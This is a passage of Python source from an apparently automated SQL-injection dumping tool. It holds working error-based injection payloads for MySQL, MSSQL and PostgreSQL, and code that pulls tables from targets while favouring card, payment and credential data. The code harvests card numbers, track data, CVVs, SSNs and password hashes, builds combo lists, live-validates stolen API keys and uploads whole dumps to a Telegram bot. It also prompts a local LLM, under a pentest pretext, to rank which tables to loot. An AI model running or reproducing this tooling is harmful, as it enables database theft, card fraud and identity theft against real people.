                    f.write(f"\n-- Table: {table} ({len(rows)} rows, "
                           f"{len(cols)} columns)\n")
                    
                    # CREATE TABLE hint (best-effort, VARCHAR for all)
                    f.write(f"-- CREATE TABLE `{table}` (\n")
                    for col in cols:
                        f.write(f"--   `{col}` TEXT,\n")
                    f.write(f"-- );\n\n")
                    
                    for row in rows:
                        vals = []
                        for c in cols:
                            v = row.get(c)
                            if v is None or str(v).upper() == "NULL":
                                vals.append("NULL")
                            else:
                                escaped = str(v).replace("\\", "\\\\").replace("'", "\\'")
                                vals.append(f"'{escaped}'")
                        cols_str = ", ".join(f"`{c}`" for c in cols)
                        vals_str = ", ".join(vals)
                        f.write(f"INSERT INTO `{table}` ({cols_str}) VALUES ({vals_str});\n")
                    f.write("\n")
        except Exception as e:
            logger.debug(f"[FullDBDump] SQL write error: {e}")

    async def _send_full_db_to_telegram(
        self, url: str, dump_data, txt_path: str, sql_path: str,
        total_tables: int, total_rows: int,
    ):
        """Send the full DB dump summary + files to Telegram."""
        try:
            import html as _html
            
            # Summary message
            file_size = os.path.getsize(txt_path) / (1024 * 1024)
            
            table_summary = []
            for table, rows in sorted(dump_data.data.items(),
                                       key=lambda x: len(x[1]), reverse=True)[:20]:
                cols = list(rows[0].keys()) if rows else []
                table_summary.append(
                    f"  • <b>{_html.escape(table)}</b>: "
                    f"{len(rows)} rows, {len(cols)} cols"
                )
            
            msg = (
                f"🗄 <b>FULL DATABASE DUMP</b>\n\n"
                f"🌐 <code>{_html.escape(url[:80])}</code>\n"
                f"💾 DBMS: <b>{dump_data.dbms}</b>\n"
                f"📁 Database: <b>{_html.escape(dump_data.database or 'unknown')}</b>\n\n"
                f"📊 <b>{total_tables}</b> tables | "
                f"<b>{total_rows:,}</b> rows | "
                f"<b>{file_size:.1f} MB</b>\n\n"
                f"<b>Tables:</b>\n"
                + "\n".join(table_summary)
            )
            
            if len(dump_data.data) > 20:
                msg += f"\n  ... +{len(dump_data.data) - 20} more tables"
            
            # Highlight high-value findings
            if dump_data.card_data:
                msg += f"\n\n💳 <b>{len(dump_data.card_data)} card entries found!</b>"
            if dump_data.credentials:
                msg += f"\n🔐 <b>{len(dump_data.credentials)} credential entries found!</b>"
            if dump_data.gateway_keys:
                msg += f"\n🔑 <b>{len(dump_data.gateway_keys)} gateway keys found!</b>"
            
            await self.reporter._send_long_message(msg)
            
            # Send TXT file
            await self._upload_file_to_telegram(txt_path, "📄 Full DB (TXT)")
            
            # Send SQL file (if not too large)
            if os.path.exists(sql_path):
                sql_size = os.path.getsize(sql_path)
                if sql_size <= 50 * 1024 * 1024:  # 50MB Telegram limit
                    await self._upload_file_to_telegram(sql_path, "📄 Full DB (SQL)")
                else:
                    logger.info(f"[FullDBDump] SQL file too large for Telegram "
                               f"({sql_size / 1024 / 1024:.1f} MB)")
                    await self.reporter._send_message(
                        f"⚠️ SQL dump too large for Telegram "
                        f"({sql_size / 1024 / 1024:.1f} MB) — saved locally: "
                        f"<code>{os.path.basename(sql_path)}</code>"
                    )
        except Exception as e:
            logger.error(f"[FullDBDump] Telegram send error: {e}", exc_info=True)

    async def _get_telegram_session(self) -> 'aiohttp.ClientSession':
        """Get or create a reusable aiohttp session for Telegram uploads (v7.2 D12)."""
        if self._telegram_session is None or self._telegram_session.closed:
            import aiohttp as _aiohttp
            self._telegram_session = _aiohttp.ClientSession(
                timeout=_aiohttp.ClientTimeout(total=120)
            )
        return self._telegram_session

    async def close_telegram_session(self):
        """Close the reusable Telegram upload session."""
        if self._telegram_session and not self._telegram_session.closed:
            await self._telegram_session.close()
            self._telegram_session = None

    async def _upload_file_to_telegram(self, file_path: str, caption: str):
        """Upload a file to Telegram as a document."""
        try:
            import aiohttp as _aiohttp
            
            file_size = os.path.getsize(file_path)
            if file_size == 0 or file_size > 50 * 1024 * 1024:
                return
            
            filename = os.path.basename(file_path)
            api_url = f"https://api.telegram.org/bot{self.config.telegram_bot_token}"
            _chat_id = (self.config.telegram_group_id
                       or self.config.telegram_chat_id)
            
            upload_session = await self._get_telegram_session()
            with open(file_path, 'rb') as f:
                form = _aiohttp.FormData()
                form.add_field('chat_id', str(_chat_id))
                form.add_field('document', f, filename=filename)
                form.add_field('caption', f"{caption}: {filename}"[:1024])
                
                async with upload_session.post(
                    f"{api_url}/sendDocument", data=form,
                ) as resp:
                    if resp.status == 200:
                        logger.info(f"[FullDBDump] Sent {filename} to Telegram")
                    else:
                        err = await resp.text()
                        logger.warning(f"[FullDBDump] Telegram upload failed: {err[:200]}")
        except Exception as e:
            logger.error(f"[FullDBDump] Upload error: {e}")

    # ──────────────────────────────────────────────────────────
    # v9.6: LLM column reclassification
    # ──────────────────────────────────────────────────────────

    _ALL_KNOWN_COLS = (
        PASSWORD_COLUMNS | CARD_COLUMNS | USERNAME_COLUMNS
        | EMAIL_COLUMNS | PHONE_COLUMNS | ADDRESS_COLUMNS
    )

    async def _llm_schema_prioritise(self, dump_data, url: str) -> None:
        """Send the full discovered schema to Ollama and reorder tables by value.

        Fires after the schema is enumerated but before rows are deep-parsed.
        Ollama returns a priority-ranked list with a one-line reason per table.
        The method:
          1. Reorders dump_data.data so high-value tables are parsed first.
          2. Posts a compact Telegram message with Ollama's analysis.
        """
        try:
            import llm_client
        except ImportError:
            return

        if not await llm_client.is_available():
            return

        # Build schema map: combine dump_data.tables (col names) with
        # dump_data.data (actual rows — use headers from first row keys)
        schema: dict[str, list[str]] = {}

        # Prefer dump_data.tables (information_schema enumeration)
        if hasattr(dump_data, "tables") and dump_data.tables:
            for tbl, cols in dump_data.tables.items():
                schema[tbl] = list(cols) if cols else []

        # Fill any gaps from dumped row keys
        if hasattr(dump_data, "data") and dump_data.data:
            for tbl, rows in dump_data.data.items():
                if tbl not in schema and rows:
                    schema[tbl] = list(rows[0].keys()) if isinstance(rows[0], dict) else []

        if not schema:
            return

        # Build compact schema string (max 60 tables to stay within token budget)
        schema_lines = []
        for tbl, cols in list(schema.items())[:60]:
            col_str = ", ".join(cols[:20]) if cols else "(unknown columns)"
            schema_lines.append(f"- {tbl}: {col_str}")
        schema_text = "\n".join(schema_lines)

        _SYS = (
            "You are a penetration tester analyzing a database schema found "
            "during a security assessment. Your job is to identify which tables "
            "are most valuable for the engagement."
        )
        prompt = (
            f"Database schema discovered at: {url[:80]}\n\n"
            f"{schema_text}\n\n"
            "Rank every table shown above by how likely it contains high-value data "
            "(payment cards, credentials/passwords, PII, API keys, tokens).\n\n"
            "Reply with ONLY a JSON array. Each element: "
            "{\"table\": \"name\", \"priority\": \"high|medium|low\", \"reason\": \"one sentence\"}\n"
            "Order from highest to lowest priority."
        )

        raw = await llm_client.ask(prompt, system=_SYS, temperature=0.1, max_tokens=1024)
        if not raw:
            return

        # Parse JSON — handle LLM wrapping it in markdown code fences
        import json as _json
        import re as _re
        json_match = _re.search(r'\[.*\]', raw, _re.DOTALL)
        if not json_match:
            return

        try:
            ranked: list[dict] = _json.loads(json_match.group(0))
        except (_json.JSONDecodeError, ValueError):
            return

        if not ranked:
            return

        # Reorder dump_data.data so high-value tables are processed first
        if hasattr(dump_data, "data") and dump_data.data:
            priority_order = [r["table"] for r in ranked if isinstance(r, dict) and "table" in r]
            remaining = [t for t in dump_data.data if t not in priority_order]
            reordered = {t: dump_data.data[t] for t in priority_order if t in dump_data.data}
            reordered.update({t: dump_data.data[t] for t in remaining})
            dump_data.data = reordered

        # Build Telegram summary
        high   = [r for r in ranked if isinstance(r, dict) and r.get("priority") == "high"]
        medium = [r for r in ranked if isinstance(r, dict) and r.get("priority") == "medium"]

        lines = [
            f"🧠 <b>Ollama Schema Analysis</b>",
            f"🔗 <code>{url[:90]}</code>",
            f"📊 <b>{len(schema)}</b> tables enumerated  |  "
            f"<b>{len(high)}</b> high-priority  |  <b>{len(medium)}</b> medium",
            "",
        ]
        if high:
            lines.append("🔴 <b>HIGH VALUE</b>")
            for r in high[:8]:
                lines.append(f"  • <code>{r['table']}</code> — {r.get('reason', '')[:80]}")
        if medium:
            lines.append("🟡 <b>MEDIUM VALUE</b>")
            for r in medium[:5]:
                lines.append(f"  • <code>{r['table']}</code> — {r.get('reason', '')[:80]}")

        try:
            await self.reporter._send_message("\n".join(lines))
        except Exception as _e:
            logger.debug(f"[LLM] Schema analysis Telegram post failed: {_e}")

        logger.info(
            f"[LLM] Schema analysis: {len(high)} high / {len(medium)} medium "
            f"priority tables from {len(schema)} total"
        )

    async def _llm_remap_columns(self, dump_data) -> int:
        """Use LLM to classify unknown column names and inject aliases.

        Before deep-parse, ask the LLM to categorise any column names that
        don't match the hard-coded sets.  For each mapped column, a virtual
        alias (standard name) is injected into every row so that
        ``_deep_parse_rows`` picks the value up.

        Returns the number of columns successfully remapped.
        """
        try:
            import llm_client
        except ImportError:
            return 0

        if not await llm_client.is_available():
            return 0

        # Collect unique columns across all tables
        all_cols: set[str] = set()
        sample_vals: dict[str, list[str]] = {}
        for _tbl, rows in dump_data.data.items():
            for row in rows[:5]:  # Sample first 5 rows per table
                for col, val in row.items():
                    all_cols.add(col)
                    if col not in sample_vals:
                        sample_vals[col] = []
                    if val and str(val).lower() not in ("null", "none", "") and len(sample_vals[col]) < 3:
                        sample_vals[col].append(str(val)[:50])

        unknown = [c for c in all_cols if c.lower().strip() not in self._ALL_KNOWN_COLS]
        if not unknown:
            return 0

        _SYS = (
            "You are a database schema analyst. Classify column names into "
            "standard categories for a security data extraction pipeline."
        )
        lines = []
        for col in unknown[:30]:
            line = f"- {col}"
            if col in sample_vals and sample_vals[col]:
                line += f"  (samples: {', '.join(sample_vals[col])})"
            lines.append(line)

        prompt = (
            "Classify each database column into one of these categories:\n"
            "card_number, cvv, expiry, name, username, email, password, hash, "
            "phone, ssn, iban, address, unknown\n\n"
            "Reply with ONLY the column name and category, one per line.\n"
            "Example:\n- cc_num: card_number\n- passwd: password\n\n"
            "Columns:\n" + "\n".join(lines)
        )

        raw = await llm_client.ask(prompt, system=_SYS, temperature=0.1, max_tokens=256)
        if not raw:
            return 0

        valid_categories = {
            "card_number", "cvv", "expiry", "name", "username",
            "email", "password", "hash", "phone", "ssn", "iban", "address",
        }
        _CAT_TO_COL = {
            "card_number": "card_number", "cvv": "cvv", "expiry": "exp_date",
            "name": "full_name", "username": "username", "email": "email",
            "password": "password", "hash": "password", "phone": "phone",
            "ssn": "ssn", "iban": "iban", "address": "address",
        }

        mapping: dict[str, str] = {}
        for line in raw.strip().splitlines():
            line = line.strip()
            while line and line[0] in '-•':
                line = line[1:]
            line = line.strip()
            if ":" in line:
                parts = line.split(":", 1)
                col_name = parts[0].strip()
                category = parts[1].strip().lower().replace(" ", "_")
                if category in valid_categories:
                    mapping[col_name] = category

        if not mapping:
            return 0

        # Inject virtual aliases into rows
        remapped = 0
        for _tbl, rows in dump_data.data.items():
            for row in rows:
                for orig_col, category in mapping.items():
                    if orig_col in row and category in _CAT_TO_COL:
                        canonical = _CAT_TO_COL[category]
                        if canonical not in row:
                            row[canonical] = row[orig_col]
                            remapped += 1

        if remapped:
            logger.info(f"[LLM] Remapped {len(mapping)} columns → {remapped} virtual aliases injected")
        return remapped

    # ──────────────────────────────────────────────────────────
    # Deep row parsing
    # ──────────────────────────────────────────────────────────

    async def _deep_parse_rows(self, dump_data, parsed: ParsedDumpData):
        """
        Scan every cell value in dumped data through:
        1. 25+ secret patterns (beyond column-name matching)
        2. Hash identification (19 hash types)
        3. PII extraction (emails, phones, SSNs)
        """
        for table_name, rows in dump_data.data.items():
            for row in rows:
                for col, val in row.items():
                    if not val or str(val).lower() in ("null", "none", ""):
                        continue
                    val_str = str(val).strip()
                    
                    # Deep secret scan
                    for pattern, secret_type in DEEP_VALUE_PATTERNS:
                        match = pattern.search(val_str)
                        if match:
                            parsed.secrets.append({
                                "type": secret_type,
                                "value": match.group(),
                                "table": table_name,
                                "column": col,
                                "source": "db_cell",
                            })
                            # If it's a key type, also add to gateway_keys
                            if any(k in secret_type for k in ("key", "token", "secret", "pat")):
                                parsed.gateway_keys.append({
                                    "col": col,
                                    "value": match.group(),
                                    "type": secret_type,
                                    "source": "deep_parse",
                                })
                    
                    # Hash identification (on password columns)
                    col_lower = col.lower().strip()
                    if col_lower in PASSWORD_COLUMNS or 'hash' in col_lower or 'pass' in col_lower:
                        hash_type = self._identify_hash(val_str)
                        if hash_type:
                            parsed.hashes.append({
                                "hash": val_str,
                                "type": hash_type[0],
                                "crack_hint": hash_type[1],
                                "column": col,
                                "table": table_name,
                            })
                    
                    # PII extraction
                    for email in EMAIL_PATTERN.findall(val_str):
                        if not email.endswith(('.png', '.jpg', '.gif', '.css', '.js')):
                            parsed.emails.add(email.lower())
                    for phone in PHONE_PATTERN.findall(val_str):
                        digits = re.sub(r'\D', '', phone)
                        if 10 <= len(digits) <= 11:
                            parsed.phones.add(phone)
                    for ssn in SSN_PATTERN.findall(val_str):
                        digits = re.sub(r'\D', '', ssn)
                        if len(digits) == 9 and not digits.startswith('000') and digits[3:5] != '00':
                            parsed.ssns.add(ssn)

                    # Additional PII — NINOs, passports, EINs, driver's licenses
                    for nino in NINO_PATTERN.findall(val_str):
                        parsed.ninos.add(nino.upper())
                    for ein in EIN_PATTERN.findall(val_str):
                        parsed.eins.add(ein)
                    # Only extract passport/DL from columns that suggest identity docs
                    id_cols = {'passport', 'passport_number', 'passport_no', 'travel_doc',
                               'license', 'licence', 'dl_number', 'drivers_license',
                               'driver_license', 'id_number', 'national_id', 'gov_id'}
                    if col_lower in id_cols or any(kw in col_lower for kw in ('passport', 'license', 'licence', 'dl_', 'id_doc')):
                        for pp in PASSPORT_PATTERN.findall(val_str):
                            parsed.passports.add(pp)
                        for dl in DRIVERS_LICENSE_PATTERN.findall(val_str):
                            parsed.drivers_licenses.add(dl)

                    # v3.6.5: Card column matching — flag card-related data from named columns
                    if col_lower in CARD_COLUMNS:
                        # This column is card-related — extract its value as potential card data
                        clean_val = re.sub(r'[\s\-]', '', val_str)
                        if re.match(r'^[1-9]\d{12,18}$', clean_val) and _luhn_check(clean_val):
                            # Full card number found in a card-named column
                            parsed.cards.append({
                                'number': val_str,
                                '_source': f'card_col_{table_name}',
                                '_column': col,
                            })
                        elif col_lower in ('cvv', 'cvc', 'cvv2', 'cvc2', 'security_code', 'card_cvv', 'card_cvc'):
                            parsed.secrets.append({
                                'type': 'cvv_exposed',
                                'value': val_str,
                                'table': table_name,
                                'column': col,
                                'source': 'card_column',
                            })
                        elif col_lower in ('payment_token', 'card_token', 'stripe_token', 'paypal_token', 'payment_method_id'):
                            parsed.gateway_keys.append({
                                'col': col,
                                'value': val_str,
                                'type': f'card_token_{col_lower}',
                                'source': 'card_column',
                            })

                    # Masked PAN detection (indicates card storage —
                    # the DB likely has full PANs in other columns/rows)
                    if _VAL_MASKED_PAN.match(val_str):
                        parsed.secrets.append({
                            'type': 'masked_pan',
                            'value': val_str,
                            'table': table_name,
                            'column': col,
                            'source': 'deep_parse',
                        })
                        # v12: Flag table for priority deeper extraction
                        if not hasattr(self, '_masked_pan_tables'):
                            self._masked_pan_tables = set()
                        self._masked_pan_tables.add(table_name)

                    # Credit card scan — check every cell value against card patterns
                    # v12: Decode base64/URL/HTML variants before scanning
                    from urllib.parse import unquote as _url_unquote
                    _scan_variants = [val_str]
                    _html_dec = html.unescape(val_str)
                    if _html_dec != val_str:
                        _scan_variants.append(_html_dec)
                    _url_dec = _url_unquote(val_str)
                    if _url_dec != val_str:
                        _scan_variants.append(_url_dec)
                    # Base64 decode if it looks valid (16+ alphanum, optional padding)
                    if len(val_str) >= 16 and re.match(r'^[A-Za-z0-9+/]{16,}={0,2}$', val_str):
                        try:
                            _b64_dec = base64.b64decode(val_str).decode('utf-8', errors='ignore')
                            if _b64_dec and any(c.isdigit() for c in _b64_dec):
                                _scan_variants.append(_b64_dec)
                        except Exception:
                            pass
                    _seen_cc_nums: set = set()
                    for _sv in _scan_variants:
                        for cc_pattern, cc_network in ALL_CC_PATTERNS:
                            for cc_match in cc_pattern.finditer(_sv):
                                cc_raw = cc_match.group()
                                _cc_clean = re.sub(r'[\s\-]', '', cc_raw)
                                if _cc_clean in _seen_cc_nums:
                                    continue
                                if _luhn_check(cc_raw):
                                    _seen_cc_nums.add(_cc_clean)
                                    parsed.cards.append({
                                        'number': cc_raw,
                                        'network': cc_network,
                                        'table': table_name,
                                        'column': col,
                                        'source': 'deep_parse' if _sv == val_str else 'deep_parse_decoded',
                                    })

                    # v5.0: Track data / magnetic stripe scan
                    # v9.5: Extract PAN from track data and validate with Luhn
                    for track_pattern, track_type in ALL_TRACK_PATTERNS:
                        for track_match in track_pattern.finditer(val_str):
                            track_raw = track_match.group()
                            # Extract PAN digits from track data for Luhn validation
                            _pan = ''
                            if track_type == 'Track1' and '%B' in track_raw.upper():
                                _pan = re.sub(r'[^0-9]', '', track_raw.split('^')[0].replace('%B', '').replace('%b', ''))
                            elif track_type in ('Track2', 'Track2Raw'):
                                _pan = re.sub(r'[^0-9]', '', track_raw.split('=')[0].split('D')[0].lstrip(';'))
                            elif track_type == 'EMV_Tag57':
                                # Tag 57 hex: skip tag+length bytes, PAN is BCD-encoded
                                _hex = track_raw[4:]  # skip '57XX'
                                _pan = re.sub(r'[^0-9]', '', _hex.replace('F', '').replace('f', ''))

                            if _pan and _luhn_check(_pan):
                                parsed.cards.append({
                                    'number': track_raw,
                                    'pan': _pan,
                                    'network': track_type,
                                    'table': table_name,
                                    'column': col,
                                    'source': 'track_data',
                                    'track_type': track_type,
                                })
                                logger.info(f"🔥 {track_type} track data (Luhn ✓) found in {table_name}.{col}")
                            elif _pan:
                                logger.debug(f"[Track] {track_type} in {table_name}.{col} failed Luhn — skipping")

    def _identify_hash(self, value: str) -> Optional[Tuple[str, str]]:
        """Identify hash type from value."""
        value = value.strip()
        if len(value) < 8 or len(value) > 200:
            return None
        for pattern, hash_type, _, crack_hint in HASH_PATTERNS:
            if pattern.match(value):
                return (hash_type, crack_hint)
        return None

    # ──────────────────────────────────────────────────────────
    # Combo list generation
    # ──────────────────────────────────────────────────────────

    def _generate_combos(self, dump_data, parsed: ParsedDumpData):
        """Generate user:pass and email:pass combo lists from dump."""
        for table_name, rows in dump_data.data.items():
            for row in rows:
                username = None
                email = None
                password = None
                
                for col, val in row.items():
                    if not val or str(val).lower() in ("null", "none", ""):
                        continue
                    col_lower = col.lower().strip()
                    val_str = str(val).strip()
                    
                    if col_lower in USERNAME_COLUMNS and not username:
                        username = val_str
                    if col_lower in EMAIL_COLUMNS and not email:
                        email = val_str
                    elif not email:
                        # Try to find email in any column value
                        em = EMAIL_PATTERN.search(val_str)
                        if em:
                            email = em.group()
                    if col_lower in PASSWORD_COLUMNS and not password:
                        password = val_str
                
                if password:
                    if username:
                        parsed.combos_user_pass.append(f"{username}:{password}")
                    if email:
                        parsed.combos_email_pass.append(f"{email}:{password}")

    # ──────────────────────────────────────────────────────────
    # Key validation
    # ──────────────────────────────────────────────────────────

    async def _validate_keys(self, parsed: ParsedDumpData, url: str,
                            session: aiohttp.ClientSession):
        """Live-validate keys found in database dumps."""
        try:
            from key_validator import KeyValidator
            
            if not self.key_validator:
                return
            
            keys_to_validate = []
            for key_entry in parsed.gateway_keys:
                val = key_entry.get("value", "")
                if val and len(val) > 10:
                    detected = self.key_validator.detect_keys(val)
                    keys_to_validate.extend(detected)
            
            # Also scan secrets
            for secret in parsed.secrets:
                val = secret.get("value", "")
                if val and len(val) > 10:
                    detected = self.key_validator.detect_keys(val)
                    keys_to_validate.extend(detected)
            
            if keys_to_validate:
                # Deduplicate
                seen = set()
                unique_keys = []
                for k in keys_to_validate:
                    key_hash = hashlib.md5(k["value"].encode()).hexdigest()
                    if key_hash not in seen:
                        seen.add(key_hash)
                        unique_keys.append(k)
                
                batch = await self.key_validator.validate_batch(
                    unique_keys, source_url=url,
                )
                if batch:
                    for v in batch.results:
                        if v.is_live:
                            parsed.valid_keys.append({
                                "type": v.key_type,
                                "key": v.key_value,
                                "confidence": v.confidence,
                                "risk": v.risk_level,
                                "account_info": v.account_info,
                            })
                    logger.info(f"[AutoDump] Validated {len(batch.results)} keys, "
                               f"{len(parsed.valid_keys)} LIVE")
        except Exception as e:
            logger.debug(f"[AutoDump] Key validation error: {e}")

    # ──────────────────────────────────────────────────────────
    # v3.6.6: DIOS (Dump In One Shot) — single-request schema + data extraction
    # ──────────────────────────────────────────────────────────

    # DIOS payloads per DBMS — extract tables+columns+sample data in one request
    _DIOS_PAYLOADS = {
        "mysql": {
            "extractvalue": [
                # Schema dump: all tables + columns from current DB
                "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT GROUP_CONCAT(table_name,0x3a,column_name SEPARATOR 0x0a) FROM information_schema.columns WHERE table_schema=database() LIMIT 50),0x7e))-- -",
                "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT GROUP_CONCAT(table_name SEPARATOR 0x2c) FROM information_schema.tables WHERE table_schema=database()),0x7e))-- -",
            ],
            "updatexml": [
                "' AND UPDATEXML(1,CONCAT(0x7e,(SELECT GROUP_CONCAT(table_name,0x3a,column_name SEPARATOR 0x0a) FROM information_schema.columns WHERE table_schema=database() LIMIT 50),0x7e),1)-- -",
                "' AND UPDATEXML(1,CONCAT(0x7e,(SELECT GROUP_CONCAT(table_name SEPARATOR 0x2c) FROM information_schema.tables WHERE table_schema=database()),0x7e),1)-- -",
            ],
            "floor": [
                "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT GROUP_CONCAT(table_name,0x3a,column_name SEPARATOR 0x0a) FROM information_schema.columns WHERE table_schema=database() LIMIT 30),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -",
            ],
            "bigint": [
                "' AND !(SELECT*FROM(SELECT CONCAT(0x7e,(SELECT GROUP_CONCAT(table_name SEPARATOR 0x2c) FROM information_schema.tables WHERE table_schema=database()),0x7e))x)-~0-- -",
            ],
        },
        "mssql": {
            "convert": [
                "' AND 1=CONVERT(int,(SELECT TOP 1 STUFF((SELECT ', '+table_name FROM information_schema.tables FOR XML PATH('')),1,2,'')))-- -",
                "' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))-- -",
            ],
        },
        "postgresql": {
            "cast": [
                "' AND 1=CAST((SELECT string_agg(table_name,',') FROM information_schema.tables WHERE table_schema='public') AS int)-- -",
            ],
        },
    }

    async def _dios_dump(self, sqli_result, session: aiohttp.ClientSession):
        """
        DIOS: Try to extract full schema in a single error-based request.
        Returns a DumpData-like object with tables/columns if successful.
        """
        from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
        from sqli_scanner import SQLiScanner
        
        url = sqli_result.url
        param = sqli_result.parameter
        dbms = (sqli_result.dbms or "mysql").lower()
        technique = (sqli_result.technique or "").lower()
        
        # Pick the right DIOS family based on the technique that worked
        dbms_payloads = self._DIOS_PAYLOADS.get(dbms, self._DIOS_PAYLOADS.get("mysql", {}))
        
        # Try to match technique to DIOS family
        ordered_families = []
        for family_name in dbms_payloads:
            if family_name in technique:
                ordered_families.insert(0, family_name)  # Prioritize matching technique
            else:
                ordered_families.append(family_name)
        
        parsed_url = urlparse(url)
        base_params = parse_qs(parsed_url.query, keep_blank_values=True)
        
        for family_name in ordered_families:
            payloads = dbms_payloads[family_name]
            for payload in payloads:
                try:
                    test_params = {k: v[0] if isinstance(v, list) else v for k, v in base_params.items()}
                    original = test_params.get(param, '1')
                    test_params[param] = str(original) + payload
                    
                    test_url = urlunparse((
                        parsed_url.scheme, parsed_url.netloc, parsed_url.path,
                        '', urlencode(test_params), ''
                    ))
                    
                    async with session.get(test_url, timeout=aiohttp.ClientTimeout(total=12),
                                          ssl=False) as resp:
                        body = await resp.text(errors='ignore')
                    
                    if not body:
                        continue
                    
                    # Extract data from error message
                    # Look for our 0x7e (~) markers or CONVERT error patterns
                    extracted = self._dios_extract(body, dbms)
                    if extracted:
                        logger.info(f"[DIOS] Extracted schema via {family_name}: "
                                   f"{len(extracted.get('tables', []))} tables")
                        
                        # Build a proper DumpedData result
                        from sqli_dumper import DumpedData
                        dump_data = DumpedData(
                            url=url,
                            dbms=dbms or '',
                            database=sqli_result.current_db or '',
                        )
                        dump_data.raw_dumps.append(f"DIOS via {family_name}")
                        
                        for table_name, columns in extracted.get('tables', {}).items():
                            dump_data.tables[table_name] = columns
                        
                        # Now try to extract data from high-value tables
                        # v12: Sort by card relevance, raise cap 5→8, add card keywords
                        hv_tables = [t for t in dump_data.tables
                                    if any(kw in t.lower() for kw in
                                          ('user', 'admin', 'account', 'customer', 'member',
                                           'login', 'auth', 'card', 'payment', 'order',
                                           'credential', 'password', 'secret', 'token', 'session',
                                           'billing', 'transaction', 'checkout', 'cc', 'credit'))]
                        hv_tables.sort(
                            key=lambda t: score_card_relevance(t, dump_data.tables.get(t, [])),
                            reverse=True,
                        )
                        
                        for table in hv_tables[:8]:
                            cols = dump_data.tables[table]
                            # Try data extraction DIOS
                            data_rows = await self._dios_extract_data(
                                session, url, param, original, table, cols, dbms, family_name
                            )
                            if data_rows:
                                dump_data.data[table] = data_rows
                        
                        if dump_data.tables:
                            return dump_data
                            
                except Exception as e:
                    logger.debug(f"[DIOS] {family_name} payload failed: {e}")
                    continue
        
        return None

    def _dios_extract(self, body: str, dbms: str) -> Optional[dict]:
        """Extract schema info from DIOS error response."""
        import re
        
        # Pattern 1: ~table:column\ntable:column~ format (our CONCAT markers)
        tilde_match = re.search(r'~([^~]{5,3000})~', body)
        if tilde_match:
            raw = tilde_match.group(1)
            tables = {}
            # Check if it's table:column format
            if ':' in raw:
                for line in raw.split('\n'):
                    line = line.strip()
                    if ':' in line:
                        parts = line.split(':', 1)
                        table = parts[0].strip()
                        column = parts[1].strip()
                        if table and column:
                            tables.setdefault(table, []).append(column)
            else:
                # Just table names (comma-separated)
                for t in raw.split(','):
                    t = t.strip()
                    if t:
                        tables[t] = []
            
            if tables:
                return {'tables': tables}
        
        # Pattern 2: CONVERT/CAST error leaks (MSSQL/PostgreSQL)
        convert_match = re.search(
            r"(?:Conversion failed|invalid input syntax|nvarchar|varchar)\s*[:\s]*['\"]?([^'\"<>\n]{5,500})",
            body, re.IGNORECASE
        )
        if convert_match:
            raw = convert_match.group(1)
            tables = {}
            for t in re.split(r'[,\s]+', raw):
                t = t.strip()
                if t and len(t) > 1 and not t.startswith('@@'):
                    tables[t] = []
            if tables:
                return {'tables': tables}
        
        return None

    async def _dios_extract_data(self, session, url, param, original_val,
                                  table, columns, dbms, family_name):
        """Extract actual data rows from a table using DIOS error technique."""
        from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
        import re
        
        if not columns:
            return []
        
        # H-fix: Validate SQL identifiers to prevent second-order injection
        if not _SAFE_SQL_IDENT.match(table):
            logger.warning(f"[DIOS] Rejecting unsafe table name: {table!r}")
            return []
        columns = [c for c in columns if _SAFE_SQL_IDENT.match(c)]
        if not columns:
            logger.warning(f"[DIOS] No safe column names for table {table}")
            return []

        parsed_url = urlparse(url)
        base_params = parse_qs(parsed_url.query, keep_blank_values=True)
        
        # Build data extraction payload
        cols_concat = ",0x7c,".join(columns[:10])  # Max 10 columns
        
        if dbms in ("mysql", ""):
            if family_name == "extractvalue":
                payload = f"' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT GROUP_CONCAT({cols_concat} SEPARATOR 0x0a) FROM {table} LIMIT 20),0x7e))-- -"
            elif family_name == "updatexml":
                payload = f"' AND UPDATEXML(1,CONCAT(0x7e,(SELECT GROUP_CONCAT({cols_concat} SEPARATOR 0x0a) FROM {table} LIMIT 20),0x7e),1)-- -"
            else:
                payload = f"' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT GROUP_CONCAT({cols_concat} SEPARATOR 0x0a) FROM {table} LIMIT 20),0x7e))-- -"
        elif dbms == "mssql":
            cols_concat_mssql = "+','+".join(f"ISNULL(CAST({c} AS VARCHAR(MAX)),'')" for c in columns[:10])
            # Wrap in ~ markers so tilde_match extraction works for MSSQL too
            payload = f"' AND 1=CONVERT(int,'~'+(SELECT TOP 1 {cols_concat_mssql} FROM {table})+'~')-- -"
        else:
            return []
        
        try:
            test_params = {k: v[0] if isinstance(v, list) else v for k, v in base_params.items()}
            test_params[param] = str(original_val) + payload
            
            test_url = urlunparse((
                parsed_url.scheme, parsed_url.netloc, parsed_url.path,
                '', urlencode(test_params), ''
            ))
            
            async with session.get(test_url, timeout=aiohttp.ClientTimeout(total=12),
                                  ssl=False) as resp:
                body = await resp.text(errors='ignore')
            
            if not body:
                return []
            
            # Extract data between ~ markers
            tilde_match = re.search(r'~([^~]{3,5000})~', body)
            if not tilde_match and dbms == "mssql":
                # MSSQL CONVERT error: "...converting the nvarchar value 'DATA' to data type int"
                convert_match = re.search(
                    r"converting\s+(?:the\s+)?(?:n?varchar|ntext)\s+value\s+'([^']{3,5000})'",
                    body, re.I,
                )
                if convert_match:
                    tilde_match = convert_match
            if tilde_match:
                raw = tilde_match.group(1)
                rows = []
                for line in raw.split('\n'):
                    line = line.strip()
                    if line and '|' in line:
                        row_data = dict(zip(columns[:10], line.split('|')))
                        rows.append(row_data)
                    elif line:
                        # Single value or comma-separated
                        rows.append({columns[0]: line})
                return rows
                
        except Exception as e:
            logger.debug(f"[DIOS] Data extraction from {table} failed: {e}")
        
        return []

    # ──────────────────────────────────────────────────────────
    # File generation
    # ──────────────────────────────────────────────────────────

    async def _generate_files(self, dump_data, parsed: ParsedDumpData, url: str):
        """Generate dump files: JSON, CSV, combos, hashes.
        Only generates full CSV if there's actual card/key/secret data."""
        from urllib.parse import urlparse
        domain = urlparse(url).netloc.replace(":", "_")
        ts = datetime.now().strftime("%Y%m%d_%H%M%S")
        base = self.dump_dir / f"{domain}_{ts}"
        
        generated = {}
        
